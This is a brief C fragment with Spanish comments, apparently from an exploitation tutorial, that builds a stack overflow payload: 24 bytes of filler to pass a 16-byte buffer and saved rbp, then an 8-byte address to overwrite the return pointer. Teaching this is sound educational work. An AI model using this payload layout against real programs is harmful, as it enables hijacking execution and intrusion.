// esquema conceptual de la carga contra buf[16]
// offset = 16 (buffer) + 8 (rbp guardado) = 24 bytes hasta el retorno
uint8_t carga[24 + 8];
memset(carga, 'A', 24);            // relleno: irrelevante, solo longitud
memcpy(carga + 24, &destino, 8);   // los 8 bytes que ret cargara en rip
